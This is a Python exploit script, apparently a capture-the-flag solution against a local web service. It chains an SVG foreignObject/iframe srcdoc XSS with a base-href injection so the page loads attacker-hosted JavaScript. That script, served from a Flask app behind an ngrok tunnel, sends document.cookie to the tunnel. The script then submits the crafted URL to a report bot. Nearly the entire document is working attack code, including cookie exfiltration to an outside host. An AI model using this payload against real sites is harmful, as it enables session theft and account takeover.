import asyncio
import httpx
from pyngrok import ngrok
from flask import Flask
from threading import Thread
import html
from urllib.parse import quote

PORT = 6666
TUNNEL = ngrok.connect(PORT, "http").public_url

print("TUNNEL:", TUNNEL)

URL = "http://localhost:11337/"

class BaseAPI:
    def __init__(self, url=URL) -> None:
        self.c = httpx.AsyncClient(base_url=url, verify=False)
        self.session = ""

class API(BaseAPI):
    def report(self, url):
        return self.c.post("/report/", data={"url": url})

def webServer():
    app = Flask(__name__)
    @app.get("/modules/main.js")
    def home():
        return f"""
        location = "{TUNNEL}?"+document.cookie
        """
    return Thread(target=app.run, args=('0.0.0.0', PORT))



payload = """
    <base href="{URL}"></base>
    <script>
        const SCRIPTS = [
            "./modules/main.js",
        ]
        for (let src of SCRIPTS) {
            const script = document.createElement("script")
            script.src = src
            document.head.appendChild(script)
        }
    </script>
""".strip().replace("{URL}", TUNNEL)
payload = f"""
<foreignObject><iframe srcdoc="{html.escape(payload)}"></iframe></foreignObject>
""".strip()

PAYLOAD = quote(payload)


async def main():
    server = webServer()
    server.start()
    api = API()
    print(URL + "/?svg=" + PAYLOAD)
    res = await api.report("http://proxy" + "/?svg=" + PAYLOAD)
    print(res.text)
    server.join()

if __name__ == "__main__":
    asyncio.run(main())
